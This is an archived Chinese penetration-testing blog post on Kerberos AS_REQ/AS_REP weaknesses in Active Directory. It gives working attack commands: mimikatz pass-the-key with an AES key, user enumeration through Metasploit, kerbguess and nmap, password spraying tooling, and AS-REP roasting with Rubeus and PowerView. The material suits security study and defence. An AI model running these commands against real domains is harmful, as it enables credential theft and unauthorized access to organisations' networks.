---
title: AS_REQ & AS_REP引出的安全问题 | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/as_req-and-as_rep-security-issues
published_at: '2020-11-12'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Kerberos
summary: 上文讲了ASREQ & ASREP的流程和各个字段的解释。本文将讲述其中产生的问题和如何利用。
license: 版权归原作者所有
content_hash: sha256:418e56db2ba86511d37d0ab6837406f43ebe7dba1aefbfa2b9f8d7ebb72b6173
---

> **原文标题**：AS_REQ & AS_REP引出的安全问题 | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/as_req-and-as_rep-security-issues>
> **发布日期**：2020-11-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)

# AS_REQ & AS_REP引出的安全问题

上文讲了ASREQ & ASREP的流程和各个字段的解释。本文将讲述其中产生的问题和如何利用。

Y4er2020年11月12日2 分钟阅读

[#Kerberos](/tags/Kerberos/)

文章目录

[Pass The Hash & Pass The Key](#pass-the-hash--pass-the-key)[用户名枚举](#用户名枚举)[密码喷洒](#密码喷洒)[AS-REPRoasting](#as-reproasting)[黄金票据](#黄金票据)[参考](#参考)

上文讲了AS_REQ & AS_REP的流程和各个字段的解释。本文将讲述其中产生的问题和如何利用。

## Pass The Hash & Pass The Key

在AS_REQ中使用用户hash加密时间戳，所以不需要明文，pth和ptk就可以实现认证获取票据。

pth不演示了，用ntlm hash搞就行，在补丁kb2871997之后可以用ptk。这个补丁具体的作用参考 <https://blog.csdn.net/Ping_Pig/article/details/109171690> 先mark

> ntlm hash is mandatory on XP/2003/Vista/2008 and before 7/2008r2/8/2012 kb2871997 (AES not available or replaceable) ; AES keys can be replaced only on 8.1/2012r2 or 7/2008r2/8/2012 with kb2871997, in this case you can avoid ntlm hash.

```
sekurlsa::ekeys
sekurlsa::pth /user:testadmin /domain:test.local /aes256:f74b379b5b422819db694aaf78f49177ed21c98ddad6b0e246a7e17df6d19d5c
```

## 用户名枚举

用户名不存在时

![image.png](./images/01.webp)

用户名存在但是密码不正确时

![image.png](./images/02.webp)

工具

```
msf auxiliary/gather/kerberos_enumusers
java –jar kerbguess.jar –r [domain] –d [user list] –s [DC IP]
nmap –p 88 –script-args krb5-enum-users.realm='[domain]',userdb=[user list] [DC IP]
```

## 密码喷洒

密码不正确时

![image.png](./images/02.webp)

密码正确时

![image.png](./images/03.webp)

通过少量密码爆破大量用户名，避免锁定账户。

工具 <https://github.com/dafthack/DomainPasswordSpray>

## AS-REPRoasting

对于域用户，如果设置了选项”Do not require Kerberos preauthentication”，此时向域控制器的88端口发送AS-REQ请求，对收到的AS-REP内容重新组合，能够拼接成”Kerberos 5 AS-REP etype 23”(18200)的格式，接下来可以使用hashcat对其破解，最终获得该用户的明文口令。

利用前提：域用户设置了选项”Do not require Kerberos preauthentication”。通常情况下，该选项默认不会开启。

![image.png](./images/04.webp)

利用

```
Rubeus.exe asreproast
```

需要域账户或者机器账户运行

![image.png](./images/05.webp)

扔到hashcat就可以了

powerview中有寻找开启了`Do not require Kerberos preauthentication`选项用户的模块。

```
Import-Module .\PowerView.ps1
Get-DomainUser -PreauthNotRequired -Verbose
```

## 黄金票据

放到后面和白银票据一起

## 参考

1. <https://www.catalog.update.microsoft.com/Search.aspx?q=KB2871997>
2. <https://daiker.gitbook.io/windows-protocol/kerberos/1>
3. <https://blog.csdn.net/Ping_Pig/article/details/109171690>
4. [域渗透——AS-REPRoasting](https://3gstudent.github.io/3gstudent.github.io/%E5%9F%9F%E6%B8%97%E9%80%8F-AS-REPRoasting/)
5. <https://github.com/r3motecontrol/Ghostpack-CompiledBinaries>

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**Kerberos协议之TGS_REQ & TGS_REP**](/posts/kerberos-tgs_req-and-tgs_rep/)

[下一篇 →**Kerberos协议之AS_REQ & AS_REP**](/posts/kerberos-as_req-and-as_rep/)

Continue reading

## 相关文章

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2020年12月22日3 分钟阅读

## [Kerberos Bronze Bit Attack 绕过约束委派限制](/posts/kerberos-bronze-bit-attack/)

Kerberos Bronze Bit Attack又称Kerberos青铜比特攻击，由国外netspi安全研究员Jake Karnes发现的漏洞，并且申请了CVE-2020-17049编号。

[#Kerberos](/tags/Kerberos/)

[→](/posts/kerberos-bronze-bit-attack/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2020年12月12日3 分钟阅读

## [XXE到域控复现(基于资源的约束委派)](/posts/xxe-to-dc-replay/)

概述 本文主要复现该文章中XXE中继的部分，主要利用的技术为通过XXE实现NTLM中继从而添加基于资源约束委派，最后拿到webdav的TGS票据。

[#Kerberos](/tags/Kerberos/)

[→](/posts/xxe-to-dc-replay/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2020年12月12日4 分钟阅读

## [Kerberos协议之基于资源的约束委派](/posts/kerberos-resource-based-constrained-delegation/)

在之前的约束委派文章中提到，如果配置受约束的委派，必须拥有SeEnableDelegation特权，该特权是敏感的，通常仅授予域管理员。为了使用户/资源更加独立，Windows Server 2012中引入了基于资源的约束委派。基于资源的约束委派允许资源配置受信任的帐户委派给他们。

[#Kerberos](/tags/Kerberos/)

[→](/posts/kerberos-resource-based-constrained-delegation/)
